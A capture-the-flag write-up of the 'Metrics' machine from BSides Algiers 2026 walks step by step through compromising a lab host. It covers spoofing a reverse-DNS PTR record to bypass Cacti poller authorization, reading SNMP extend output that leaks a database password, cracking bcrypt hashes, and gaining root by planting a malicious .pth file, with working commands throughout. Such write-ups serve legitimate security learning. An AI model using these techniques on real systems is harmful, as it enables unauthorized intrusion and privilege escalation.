---
description: "A Hard Linux box where default Poweradmin credentials hand over the reverse DNS zone, and a PTR record pointing at a Cacti poller name bypasses remote_agent.php authorization (CVE-2026-22802). Cacti then walks its own SNMP agent and leaks a reused password, and a .pth file in a group-writable dist-packages turns a sudo Python script into root."
tags: ["python-library-hijack", "cacti", "CVE"]
title: "BSides-2k26: Metrics"
date: 2026-12-17
draft: false
---

![The challenge card on the CTF platform](/images/writeups/bsides-algiers-2026-metrics/challenge-card.png)
*1000 points, rated Hard.*

Metrics was one of the four machines at BSides Algiers this year, and I ended up
being the only one to solve it. The CTF had a no-AI rule, so it was just me and
a search engine, and that made finding the right exploits and CVEs a lot harder
than it sounds. A search engine doesn't follow what you're thinking. It only
matches the words you type, so you already need a rough idea of what you're
looking for before it can help you find it, and working out what to type, on my
own, was a big part of the challenge. It made the box difficult, but definitely
enjoyable.

If you just want the gist: a DNS admin panel with default credentials lets me
edit reverse DNS records, and Cacti uses reverse DNS to decide which machines
are its pollers. Once Cacti believes I'm one of them, it walks its own SNMP for
me, and that leaks a password. From there it's password reuse up to romeo, and
root comes from a Python package directory with the wrong permissions. The
target is `10.10.20.30`.

![The full attack chain](/images/writeups/bsides-algiers-2026-metrics/chain.png)

## Recon

A full TCP scan only found three open ports:

```text
…/machines/metric 10.8.0.6 ❯ nmap -Pn -sT -p- --min-rate 1500 -sV -sC 10.10.20.30
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
53/tcp open  domain  PowerDNS Authoritative Server 4.8.3
80/tcp open  http    Apache httpd 2.4.58
```

There was nothing to do with SSH yet, but port 53 caught my eye. PowerDNS
running as an *authoritative* server means this machine is the one answering
DNS questions for a domain, not just a client asking them. I didn't know how
much that would matter yet, but it's not something you see on every box.

### Looking for more than one website

The site on port 80 (`metrics.htb`) is a company page for metricscorp, and it
didn't have much going on. The only thing I took away from it was the team
section:

![The metricscorp team page](/images/writeups/bsides-algiers-2026-metrics/metrics-team.png)
*Three names, and the emails hint that usernames are just first names.*

I noted marcus, romeo and christina for later. Fuzzing the site's directories
only gave back the usual asset folders:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
img                     [Status: 301, Size: 308, Words: 20, Lines: 10]
javascript              [Status: 301, Size: 315, Words: 20, Lines: 10]
css                     [Status: 301, Size: 308, Words: 20, Lines: 10]
server-status           [Status: 403, Size: 276, Words: 20, Lines: 10]
```

When the main site is this empty, the interesting stuff is usually sitting on
another virtual host, so I fuzzed the `Host` header for subdomains instead:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://10.10.20.30/ -H "Host: FUZZ.metrics.htb" \
     -w ~/tools/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -fw 20
dns                     [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 249ms]
:: Progress: [5000/5000] :: Job [1/1] :: 405 req/sec :: Duration: [0:00:20] :: Errors: 0 ::
```

Only one name survived: `dns.metrics.htb`, which redirects to a login page.

> The `-fw 20` is what makes this readable. When Apache gets a `Host` it doesn't
> know, it falls back to the default site, and that page is 20 words long.
> Without the filter, all 5000 guesses look like hits. Filtering out every
> 20-word response leaves only names the server actually treats differently.

## Getting into the DNS panel

`dns.metrics.htb` turned out to be Poweradmin, a web interface for managing
PowerDNS zones. Fuzzing its directories gave back `templates`, `lib`, `inc`,
`locale`, `vendor`, a `LICENSE` file and so on, which matches Poweradmin's source
layout, so at least I knew exactly what I was looking at.

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://dns.metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
templates               [Status: 301, Size: 322, Words: 20, Lines: 10]
lib                     [Status: 301, Size: 316, Words: 20, Lines: 10]
inc                     [Status: 301, Size: 316, Words: 20, Lines: 10]
[...]
vendor                  [Status: 301, Size: 319, Words: 20, Lines: 10]
LICENSE                 [Status: 200, Size: 32473, Words: 5350, Lines: 623]
```

Knowing what it is doesn't log me in, though, and I had no credentials.

### Down the SNMP rabbit hole

Since the box was already running its own DNS, I figured it might be running
other infrastructure services too, so I ran a UDP scan. It found SNMP:

```text
…/machines/metric 10.8.0.6 ❯ sudo nmap -sU -T4 10.10.20.30
PORT      STATE         SERVICE
53/udp    open          domain
161/udp   open          snmp
| snmp-info:
|   enterprise: net-snmp
|   engineIDFormat: unknown
|   engineIDData: 90c784434e5ce56900000000
|   snmpEngineBoots: 7
|_  snmpEngineTime: 11h05m00s
```

That `snmp-info` block says more than it looks like. The nmap script gets it by
sending an SNMPv3 request, and the engine ID, boot count and engine time are what
a v3 agent hands back during discovery. So the agent speaks SNMPv3, which matters
for how you attack it.

In SNMPv1 and v2c, the only secret is the community string, basically a shared
password like `public`. SNMPv3 replaces that with actual user accounts. The nice
part for an attacker is that even without a password, a v3 agent answers
differently for a username it knows than for one it doesn't, so you can at least
check whether a user exists.

I tried both angles. Brute forcing community strings with `onesixtyone` came back
empty from two different wordlists, and every username I had from the website
came back unknown:

```text
…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/common.txt
Scanning 1 hosts, 4755 communities

…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/SecLists/Discovery/SNMP/snmp-onesixtyone.txt
Scanning 1 hosts, 3218 communities

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u admin 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u marcus 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u romeo 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u christina 10.10.20.30
snmpwalk: Unknown user name
```

![The "this is fine" dog sitting in a burning room](/images/writeups/bsides-algiers-2026-metrics/this-is-fine.gif)
*Me, somewhere around the fourth unknown user name.*

I spent a good while down here trying to find a way into that agent, and got
nowhere. At some point the challenge author, sleep_well, helped me out and told me the way
forward was simpler than I was imagining. That's when it popped into my head
that I had never tried default credentials on the Poweradmin login.

It was `admin:admin` all along.

### Inside Poweradmin

Poweradmin manages two zones here:

![Poweradmin zone list](/images/writeups/bsides-algiers-2026-metrics/poweradmin-zones.png)
*Two zones, both owned by admin: a reverse zone and the forward `metrics.htb` zone.*

Searching for `_` (a SQL `LIKE` wildcard in Poweradmin's search) lists every
record in both zones at once:

![Every record in both zones](/images/writeups/bsides-algiers-2026-metrics/poweradmin-records.png)
*`metrics-cacti` and `hq-poller` were not in my subdomain wordlist. This is the
only reason I found the Cacti instance at all.*

The forward zone is how I found out the rest of the infrastructure even exists.
The reverse zone, `10.in-addr.arpa`, is the one this box is really about.

Reverse DNS answers the opposite question to normal DNS: given an IP, what's its
name? You can see how it's stored in the box's own record:

![The 10.in-addr.arpa reverse zone](/images/writeups/bsides-algiers-2026-metrics/reverse-zone.png)
*`30.20.10.10.in-addr.arpa` is `10.10.20.30` written backwards, and it maps to
`hq-poller.metrics.htb`. The empty row at the bottom is where new records go.*

This zone covers every `10.x.x.x` address, and as admin I can add records to it.
My VPN IP is a `10.x` address, so I get to decide what name it reverse-resolves
to.

At that point I had no use for this. That changed as soon as I opened Cacti.

## Becoming a Cacti poller

### A Cacti instance and a handful of CVEs that went nowhere

`metrics-cacti.metrics.htb` is a Cacti login page, and it gives its version away
right at the bottom:

![Cacti 1.2.30 login](/images/writeups/bsides-algiers-2026-metrics/cacti-login.png)
*Cacti 1.2.30.*

Cacti has a long CVE history, so I did what everyone does with a version number
and started going through the recent ones. I tried CVE-2026-40079 first, a
command injection in Cacti's `escape_command()` function. Then I found a trendy
public PoC, [Cacti-4HTTP2ROOT](https://github.com/tc4dy/Cacti-4HTTP2ROOT-PoC-Exploit),
which chains a SQL injection into command execution through the poller. It looked
promising, and I tested a few different variants of it, but none of them worked.
I also went through an LFI and another SQL injection whose names I don't even
remember anymore. Nothing went anywhere.

Then I found [this writeup on CVE-2026-22802](https://www.pwntricks.com/Cacti-Authentication-Bypass-0Day-CVE-2026-22802),
an authentication bypass in Cacti 1.2.x, and everything suddenly made sense. The
DNS panel, the SNMP service I couldn't get into, the second poller sitting in the
zone records: none of them were random. Each one was a step into this exploit.

### What the bug is

Cacti can run in a distributed setup: one main server, plus extra machines called
**pollers** that go out, collect stats, and report back through an endpoint
called `remote_agent.php`. The main server obviously shouldn't let just anyone
report in as a poller, so the endpoint checks who's calling.

The problem is how it checks. Cacti takes the caller's IP, does a reverse DNS
lookup on it, and if the name that comes back is one of its known pollers, the
caller is trusted. That's it. And as we saw in Poweradmin, the reverse DNS answer
for a `10.x` address is something I can write myself.

It's like a bouncer who reads the name stitched on your jacket instead of
checking an ID. If you can stitch your own jacket, you can put any name on it.

This check also only kicks in when Cacti has more than one poller configured,
and the `hq-poller` record in the zone was a hint that this one does.

Without any setup, the endpoint refuses me:

```text
…/machines/metric 10.8.0.6 ❯ curl http://metrics-cacti.metrics.htb/remote_agent.php
FATAL: Client authorization failed. You are not authorized to use this service
```

### Making my IP a poller

So the plan was to make my own IP reverse-resolve to `hq-poller.metrics.htb`.
My VPN IP during the event was `10.8.0.6`, which in reverse DNS is written
`6.0.8.10.in-addr.arpa`, so that's the record I set up in the `10.in-addr.arpa`
zone, pointing at the poller's name:

![PTR record pointing my IP at hq-poller](/images/writeups/bsides-algiers-2026-metrics/ptr-hq-poller.png)
*My IP (`10.8.0.6`, written backwards) now reverse-resolves to
`hq-poller.metrics.htb`.*

Asking the box's DNS about my IP confirms it, and the same request that was
refused a minute ago now returns actual poller data:

```text
…/machines/metric 10.8.0.6 ❯ dig -x 10.8.0.6 @10.10.20.30 +short
hq-poller.metrics.htb.

…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=polldata&[...]'
[{"value":"114","rrd_name":"proc","local_data_id":"1"}]
```

As far as Cacti is concerned, I'm `hq-poller` now.

## Back to SNMP, through Cacti

Being a poller gives access to the actions `remote_agent.php` offers pollers:
`polldata`, `runquery`, `ping`, `snmpget`, `snmpwalk`, `graph_json` and
`discover`. I took it step by step, and `snmpwalk` is where things get
interesting, because it brings back the SNMP agent from the rabbit hole earlier.

I couldn't talk to that agent from my machine. Cacti can, though: monitoring the
box over SNMP is its whole job, so it already has whatever it needs to read the
agent. With `snmpwalk`, it does the reading for me. Walking the basic system
info first:

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.2.1.1'
{".1.3.6.1.2.1.1.1.0":"Linux metrics 6.8.0-110-generic #110-Ubuntu SMP PREEMPT_DYNAMIC [...] x86_64",
 ".1.3.6.1.2.1.1.4.0":"Me me@example.org",
 ".1.3.6.1.2.1.1.5.0":"metrics",
 ".1.3.6.1.2.1.1.6.0":"Sitting on the Dock of the Bay",
 [...]}
```

So I was reading the box's own SNMP agent.

> SNMP exposes a huge amount of information, and you could spend hours walking
> interfaces, processes and installed packages. A CTF box usually hides its
> secret somewhere niche, something you don't see much in the wild, so instead
> of dumping everything I focused on the less popular OIDs and patterns.

To figure out which ones were worth reading, I went through the [SNMP RCE page on HackTricks](https://hacktricks.wiki/en/network-services-pentesting/pentesting-snmp/snmp-rce.html),
which pointed me at the NET-SNMP **extend** table. Extend lets an admin attach a
script to an OID, so reading that OID runs the script and returns its output. If
an admin has wired something chatty in there, it's worth a look:

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.4.1.8072.1.3.2'
{[...]
 ".1.3.6.1.4.1.8072.1.3.2.2.1.2.10.97.112.112.95.104.101.97.108.116.104":"/opt/monitoring/scripts/app_health_check.sh",
 [...]
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.2":"=== Metrics Health Report ===",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.3":"MySQL: OK for user: cacti, pass: Th3_M0n1t0r_Guy#2024",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.4":"Apache: OK",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.5":"PowerDNS: OK",
 [...]}
```

There's an extend called `app_health` (that long run of numbers at the end of
each OID is just the name `app_health` in ASCII) that runs
`/opt/monitoring/scripts/app_health_check.sh`. The script checks that MySQL is
up, and prints the credentials it used to check: `cacti` /
`Th3_M0n1t0r_Guy#2024`.

> HackTricks calls this "SNMP RCE" because with write access to the agent you
> could add your own extend commands. Through Cacti I could only read, but
> reading was enough.

## Shell as marcus

That password belongs to a MySQL user, but MySQL wasn't reachable from outside,
and passwords tend to get reused, so I tried it on SSH. It didn't work as-is, for
any of the usernames I had. So I started playing with it: swapping the year for
2025 and 2026, trying it against cacti, marcus, romeo and christina, and so on.
What finally worked was dropping the hashtag, `Th3_M0n1t0r_Guy2024`, for marcus:

```text
…/machines/metric 10.8.0.6 ❯ ssh marcus@10.10.20.30

marcus@metrics:~$ id
uid=1000(marcus) gid=1000(marcus) groups=1000(marcus)

marcus@metrics:~$ cat user.txt
shellmates{**************}
```

## Shell as romeo

marcus needs a password for sudo, and linpeas didn't find anything useful on him
either. What I did notice was that `/home/romeo` existed, so romeo was the next
user to aim for:

```text
marcus@metrics:~$ ls -la /home
drwxr-x---  4 admin  admin  4096 Dec 18 07:33 admin
drwxr-x---  4 marcus marcus 4096 Dec 18 07:41 marcus
drwxr-x---  3 romeo  romeo  4096 Dec 18 07:41 romeo
```

When a user has nothing on them, looking at services that only listen locally is
a pretty standard next move for lateral movement. Databases in particular tend
to hold other users' hashes. Listing the listening ports showed MySQL bound to
`127.0.0.1`, which is why it never showed up in my nmap scans:

```text
marcus@metrics:~$ ss -tulnp
Netid  State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
udp    UNCONN  0       0             0.0.0.0:53          0.0.0.0:*
udp    UNCONN  0       0             0.0.0.0:161         0.0.0.0:*
tcp    LISTEN  0       151         127.0.0.1:3306        0.0.0.0:*
tcp    LISTEN  0       128           0.0.0.0:53          0.0.0.0:*
tcp    LISTEN  0       4096          0.0.0.0:22          0.0.0.0:*
tcp    LISTEN  0       70          127.0.0.1:33060       0.0.0.0:*
tcp    LISTEN  0       511                 *:80                *:*
```

And this time the leaked credentials work exactly as SNMP gave them, hashtag
included:

```text
marcus@metrics:~$ mysql -u cacti -h localhost -p
Enter password: Th3_M0n1t0r_Guy#2024
Server version: 8.0.45-0ubuntu0.24.04.1 (Ubuntu)
```

So the box has two almost identical passwords: one with the hashtag for the
database, and one without it for marcus's account.

Cacti stores its web users in the `user_auth` table, and romeo has an account
there:

```text
mysql> SELECT username, password FROM cacti.user_auth;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$HJ3zFIN6s4jRaePMWXiNAOy/Q9Kfa4lCb.rr9yyI7AX.SVesvJqui |
| guest    | 43e9a4ab75570f5b                                             |
| romeo    | $2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu |
+----------+--------------------------------------------------------------+
```

`$2y$` is bcrypt, which is hashcat mode 3200, and it falls to rockyou:

```text
…/machines/metric 10.8.0.6 ❯ hashcat -m 3200 romeo.hash ~/tools/wordlists/rockyou.txt
$2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu:moneymaker
```

romeo reused it for his system account too, and his sudo rule is the last
door:

```text
romeo@metrics:~$ id
uid=1001(romeo) gid=1002(romeo) groups=1002(romeo),1001(devs)

romeo@metrics:~$ sudo -l
User romeo may run the following commands on metrics:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

Note the `devs` group, it matters in a minute.

## Shell as root

The sudo rule only lets romeo run one fixed command, so the first thing I did was
read the script itself:

```text
romeo@metrics:~$ cat /opt/monitoring/scripts/get_stats.py
#!/usr/bin/env python3
import psutil
import os
import sys

def check_privileges():
    if os.geteuid() != 0:
        print("[-] Error: Advanced diagnostics require root privileges.")
        [...]

def memory_info():
    print("="*40, "Memory Information", "="*40)
    svmem = psutil.virtual_memory()
    print(f"Total: {svmem.total / (1024**3):.2f} GB")
    [...]

def cpu_info():
    [...]

def disk_info():
    [...]
```

It just prints memory, CPU and disk stats. It takes no arguments and never reads
anything from me, so there's no input to inject into. The only thing I could
influence was the context it runs in, and that's when it hit me: the script
imports `psutil`, and if I can control which `psutil` Python ends up loading, I
control code that runs as root. That's Python library hijacking, so I went
through the technique step by step.

> This [article on Python library hijacking](https://medium.com/@betigetin/linux-privilege-escalation-python-library-hijacking-f5030d50ddcd)
> helped me a ton here. The idea is that Python looks for a module by going
> through the directories in `sys.path` in order and loading the first match. If
> you can write to the library file itself, write to a directory that comes
> before it in that list, or pass your own `PYTHONPATH` through sudo, the root
> script ends up running your code.

Following it, I checked where `psutil` actually loads from, and whether I could
touch it:

```text
romeo@metrics:~$ python3 -c 'import psutil; print(psutil.__file__)'
/usr/lib/python3/dist-packages/psutil/__init__.py

romeo@metrics:~$ ls -la /usr/lib/python3/dist-packages/psutil/__init__.py
-rw-r--r-- 1 root root 89169 Apr  8  2024 /usr/lib/python3/dist-packages/psutil/__init__.py
```

Owned by root and not writable, so editing the library directly was out. Next
was the search path itself:

```text
romeo@metrics:~$ python3 -c 'import sys; print("\n".join(sys.path))'

/usr/lib/python312.zip
/usr/lib/python3.12
/usr/lib/python3.12/lib-dynload
/usr/local/lib/python3.12/dist-packages
/usr/lib/python3/dist-packages
```

That empty first line is the current directory, which Python always checks
first. Going through each of these directories and checking who can write to it,
one stood out:

```text
romeo@metrics:~$ ls -ld /usr/lib/python3/dist-packages
drwxrwxr-t 167 root devs 12288 Dec 18 07:41 /usr/lib/python3/dist-packages
```

The whole `dist-packages` folder belongs to the `devs` group, and the group can
write to it. romeo is in `devs`, so he can create files in there.

That still didn't map exactly onto anything in the blog. The writable directory
is the same one psutil already lives in, and it's the last one in the list, so
there's nothing "before" it for me to plant a fake `psutil` in. The script's own
folder is root-owned, so the current-directory trick is out too, and sudo runs
with `env_reset` and no `SETENV`, so I can't pass my own `PYTHONPATH` either.

None of the methods fit as written, but the blog gave me the right way of looking
at the problem: what matters is which part of Python's import chain you can
write to. So I stopped trying to force one of its methods and went back to the
one directory I could write to, to work out what I could actually do with it.

The answer was in that `t` at the end of the permissions. That's the sticky bit,
the same thing `/tmp` uses. In a folder everyone can write to, the sticky bit
means you can only rename or delete files you own. It's what lets a shared folder
stay usable without people deleting each other's files, and here it's what lets
`devs` add things to `dist-packages` without being able to replace root's
packages. So swapping out psutil was off the table for good. I could add new
files to the folder Python loads packages from, but not touch the existing ones.

That's where I started looking for something Python would run just because a
file exists in that folder, and found `.pth` files.

> This [article on persistence through `.pth` files](https://medium.com/@dfirloading/persistence-through-python-pth-files-695a9a34bba2)
> is where the technique clicked for me. A `.pth` file in a packages folder
> normally just lists extra paths for Python to search, but every time the
> interpreter starts, any line in it that begins with `import` is executed as
> code, before the actual script runs.

There were already two `.pth` files on the box, so this folder is definitely
being read at startup:

```text
romeo@metrics:~$ ls /usr/lib/python3/dist-packages/*.pth
/usr/lib/python3/dist-packages/distutils-precedence.pth
/usr/lib/python3/dist-packages/zope.interface-6.1-nspkg.pth
```

The sticky bit stops me from deleting those, but nothing stops me from adding my
own. And since `sudo` starts Python as root to run `get_stats.py`, my `.pth`
gets executed as root too, before `get_stats.py` even begins:

```bash
echo 'import os; os.system("id > /tmp/rid; cat /root/root.txt > /tmp/flag; chmod 777 /tmp/rid /tmp/flag")' \
  > /usr/lib/python3/dist-packages/pwn.pth
sudo /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

The script prints its usual memory stats like nothing happened, and my line has
already run as root:

```text
romeo@metrics:~$ cat /tmp/rid
uid=0(root) gid=0(root) groups=0(root)

romeo@metrics:~$ cat /tmp/flag
shellmates{**************}
```

## Final thoughts

What I liked most about Metrics is how every piece ended up being part of one
exploit. The DNS panel, the SNMP agent I couldn't touch, the extra poller in the
zone: on their own they looked like separate things to poke at, and I treated
them that way for a while. Once I found the right CVE, they all fell into place
at the same time.

The CVE hunt taught me something too. I burned time on RCE, SQLi and LFI bugs
because they were newer and sounded stronger, but none of them used anything the
box had set up for me. When the box goes out of its way to hand you a DNS server
you can edit, the right bug is probably the one that needs it.

